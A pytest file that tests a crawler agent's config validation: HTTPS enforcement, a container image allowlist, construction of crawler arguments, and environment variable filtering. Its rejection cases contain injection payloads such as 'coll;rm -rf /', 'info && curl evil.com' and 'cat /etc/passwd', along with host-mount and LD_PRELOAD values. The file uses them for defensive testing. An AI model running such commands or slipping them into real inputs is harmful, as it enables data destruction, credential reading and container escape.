"""Black-box tests for agent config, URL validation, and image/arg/env allowlists."""

from __future__ import annotations

import pytest

from sd_agent.config import (
    AgentConfig,
    ConfigError,
    ImageNotAllowedError,
    InsecureUrlError,
    InvalidCrawlerArgsError,
    parse_image_allowlist,
    sanitize_task_env,
    validate_and_build_crawler_args,
    validate_crawler_image,
)


def test_agent_config_rejects_http_unless_allow_insecure() -> None:
    with pytest.raises(InsecureUrlError):
        AgentConfig.from_env({"SD_MAIN_URL": "http://archive.example.com"})

    cfg = AgentConfig.from_env(
        {
            "SD_MAIN_URL": "http://archive.example.com/",
            "SD_AGENT_ALLOW_INSECURE": "1",
        }
    )
    assert cfg.main_url == "http://archive.example.com"
    assert cfg.allow_insecure is True


def test_agent_config_accepts_https_and_validates_bounds() -> None:
    cfg = AgentConfig.from_env(
        {
            "SD_MAIN_URL": "https://archive.example.com/",
            "SD_REGISTRATION_CODE": " sdr_abc123 ",
            "SD_SLOTS": "4",
            "SD_REGION": " eu-west ",
            "SD_GATEWAY_PORT": "9100",
        }
    )
    assert cfg.main_url == "https://archive.example.com"
    assert cfg.registration_code == "sdr_abc123"
    assert cfg.slots == 4
    assert cfg.region == "eu-west"
    assert cfg.gateway_port == 9100

    for bad_env in (
        {"SD_MAIN_URL": ""},
        {"SD_MAIN_URL": "ftp://archive.example.com"},
        {"SD_MAIN_URL": "https://"},
        {"SD_MAIN_URL": "https://archive.example.com", "SD_SLOTS": "0"},
        {"SD_MAIN_URL": "https://archive.example.com", "SD_SLOTS": "17"},
        {"SD_MAIN_URL": "https://archive.example.com", "SD_SLOTS": "abc"},
        {"SD_MAIN_URL": "https://archive.example.com", "SD_GATEWAY_PORT": "70000"},
    ):
        with pytest.raises(ConfigError):
            AgentConfig.from_env(bad_env)


@pytest.mark.parametrize(
    "image",
    [
        "docker.io/webrecorder/browsertrix-crawler:1.0",
        "docker.io/webrecorder/browsertrix-crawler:1.12.3-beta",
        "docker.io/webrecorder/browsertrix-crawler:latest",
    ],
)
def test_validate_crawler_image_accepts_default_glob(image: str) -> None:
    assert validate_crawler_image(image) == image


@pytest.mark.parametrize(
    "image",
    [
        "",
        "  docker.io/webrecorder/browsertrix-crawler:1.0  ",
        "evil.registry.io/webrecorder/browsertrix-crawler:1.0",
        "webrecorder/browsertrix-crawler:1.0",
        "docker.io/webrecorder/other-image:1.0",
        "docker.io/webrecorder/browsertrix-crawler:1.0;rm -rf /",
        "docker.io/webrecorder/browsertrix-crawler:../evil",
    ],
)
def test_validate_crawler_image_rejects_arbitrary_or_unsafe_images(image: str) -> None:
    with pytest.raises(ImageNotAllowedError):
        validate_crawler_image(image)


def test_validate_crawler_image_custom_allowlist() -> None:
    allowlist = parse_image_allowlist("ghcr.io/stardream/*, registry.internal/crawler:v*")
    assert validate_crawler_image("ghcr.io/stardream/crawler:2.0", allowlist) == (
        "ghcr.io/stardream/crawler:2.0"
    )
    assert validate_crawler_image("registry.internal/crawler:v1.2", allowlist) == (
        "registry.internal/crawler:v1.2"
    )
    with pytest.raises(ImageNotAllowedError):
        validate_crawler_image("docker.io/webrecorder/browsertrix-crawler:1.0", allowlist)


def test_validate_and_build_crawler_args_builds_expected_argv() -> None:
    argv = validate_and_build_crawler_args(
        {
            "workers": 2,
            "sizeLimit": 1073741824,
            "timeLimit": 3600,
            "maxPageLimit": 500,
            "diskUtilization": 85,
            "delay": 1.5,
            "generateWACZ": True,
            "headless": False,
            "saveProfile": True,
            "logging": "stats,errors",
            "collection": "my-coll_1.0",
            "saveState": "always",
            "behaviors": "autoscroll,autoplay",
            "waitUntil": "networkidle0",
            "text": None,
        },
        config_path="/crawls/crawl-config.json",
        redis_store_url="redis://redis:6379/3",
        profile_key="org-1/profiles/my-profile.tar.gz",
    )

    assert argv == [
        "crawl",
        "--config",
        "/crawls/crawl-config.json",
        "--redisStoreUrl",
        "redis://redis:6379/3",
        "--profile",
        "@profiles/my-profile.tar.gz",
        "--workers",
        "2",
        "--sizeLimit",
        "1073741824",
        "--timeLimit",
        "3600",
        "--maxPageLimit",
        "500",
        "--diskUtilization",
        "85",
        "--delay",
        "1.5",
        "--generateWACZ",
        "--saveProfile",
        "--logging",
        "stats,errors",
        "--collection",
        "my-coll_1.0",
        "--saveState",
        "always",
        "--behaviors",
        "autoscroll,autoplay",
        "--waitUntil",
        "networkidle0",
    ]


@pytest.mark.parametrize(
    ("bad_args", "profile_key"),
    [
        ({"volume": "/:/host"}, None),
        ({"--volume": "/:/host"}, None),
        ({"bind": "/etc:/mnt"}, None),
        ({"entrypoint": "/bin/sh"}, None),
        ({"unknownFlag": "1"}, None),
        ({"collection": "coll;rm -rf /"}, None),
        ({"collection": "coll$(id)"}, None),
        ({"collection": "coll`id`"}, None),
        ({"logging": "info && curl evil.com"}, None),
        ({"behaviors": "scroll|cat /etc/passwd"}, None),
        ({"collection": "-v /:/host"}, None),
        ({"collection": "host:/container"}, None),
        ({"logging": "info\nevil"}, None),
        ({"workers": 0}, None),
        ({"workers": 65}, None),
        ({"workers": True}, None),
        ({"delay": -0.5}, None),
        ({"saveState": "sometimes"}, None),
        ({"generateWACZ": "true"}, None),
        ({"saveProfile": True}, None),
    ],
)
def test_validate_and_build_crawler_args_rejects_disallowed_inputs(
    bad_args: dict[str, object], profile_key: str | None
) -> None:
    with pytest.raises(InvalidCrawlerArgsError):
        validate_and_build_crawler_args(
            bad_args,
            redis_store_url="redis://redis:6379/0",
            profile_key=profile_key,
        )


@pytest.mark.parametrize(
    ("config_path", "redis_url", "profile_key"),
    [
        ("/crawls/../etc/passwd", "redis://redis:6379/0", None),
        ("/crawls/crawl config.json", "redis://redis:6379/0", None),
        ("/crawls/crawl-config.json", "http://redis:6379/0", None),
        ("/crawls/crawl-config.json", "redis://redis:6379/0;id", None),
        ("/crawls/crawl-config.json", "redis://redis:6379/0", "../secret.tar.gz"),
        ("/crawls/crawl-config.json", "redis://redis:6379/0", "/abs/profile.tar.gz"),
        ("/crawls/crawl-config.json", "redis://redis:6379/0", "-bad.tar.gz"),
    ],
)
def test_validate_and_build_crawler_args_rejects_bad_paths_and_urls(
    config_path: str, redis_url: str, profile_key: str | None
) -> None:
    with pytest.raises(InvalidCrawlerArgsError):
        validate_and_build_crawler_args(
            {},
            config_path=config_path,
            redis_store_url=redis_url,
            profile_key=profile_key,
        )


def test_validate_and_build_crawler_args_profile_store_path_stripping() -> None:
    # Matching store_path prefix (with or without trailing slash) is stripped cleanly
    argv = validate_and_build_crawler_args(
        {},
        redis_store_url="redis://redis:6379/0",
        profile_key="org-1/sub/profiles/my-profile.tar.gz",
        store_path="org-1/sub/",
    )
    assert argv[-2:] == ["--profile", "@profiles/my-profile.tar.gz"]

    # Non-matching store_path falls back to stripping only the first path segment
    argv_other = validate_and_build_crawler_args(
        {},
        redis_store_url="redis://redis:6379/0",
        profile_key="org-1/profiles/my-profile.tar.gz",
        store_path="org-1/crawls/c1",
    )
    assert argv_other[-2:] == ["--profile", "@profiles/my-profile.tar.gz"]

    # Partial prefix name must not be stripped mid-segment
    argv_partial = validate_and_build_crawler_args(
        {},
        redis_store_url="redis://redis:6379/0",
        profile_key="org-10/profiles/my-profile.tar.gz",
        store_path="org-1",
    )
    assert argv_partial[-2:] == ["--profile", "@profiles/my-profile.tar.gz"]

    # Single-segment profile_key without slash is preserved as-is
    argv_flat = validate_and_build_crawler_args(
        {},
        redis_store_url="redis://redis:6379/0",
        profile_key="my-profile.tar.gz",
    )
    assert argv_flat[-2:] == ["--profile", "@my-profile.tar.gz"]

    # Trailing slash leaving empty relative profile path is rejected
    with pytest.raises(InvalidCrawlerArgsError):
        validate_and_build_crawler_args(
            {},
            redis_store_url="redis://redis:6379/0",
            profile_key="org-1/",
            store_path="org-1",
        )


def test_sanitize_task_env_filters_and_validates() -> None:
    assert sanitize_task_env(None) == {}
    assert sanitize_task_env({}) == {}

    sanitized = sanitize_task_env(
        {
            "STORE_PATH": "org-1/crawls/c1",
            "STORE_FILENAME": "archive.wacz",
            "WARC_PREFIX": "crawl",
            "STORE_USER": "user-1",
            "CRAWL_ID": "c1",
            "LD_PRELOAD": "/tmp/evil.so",
            "PATH": "/evil/bin",
            "AWS_SECRET_ACCESS_KEY": "do-not-pass",
            "STORE_SECRET_KEY": "do-not-pass",
            "WARC_NONE": None,
        }
    )
    assert sanitized == {
        "STORE_PATH": "org-1/crawls/c1",
        "STORE_FILENAME": "archive.wacz",
        "WARC_PREFIX": "crawl",
        "STORE_USER": "user-1",
        "CRAWL_ID": "c1",
    }

    for bad_env in (
        {"STORE_PATH": "../escape"},
        {"STORE_PATH": "/absolute/path"},
        {"CRAWL_ID": "c1\nevil=1"},
        {"WARC_PREFIX": "ok\x00bad"},
    ):
        with pytest.raises(InvalidCrawlerArgsError):
            sanitize_task_env(bad_env)
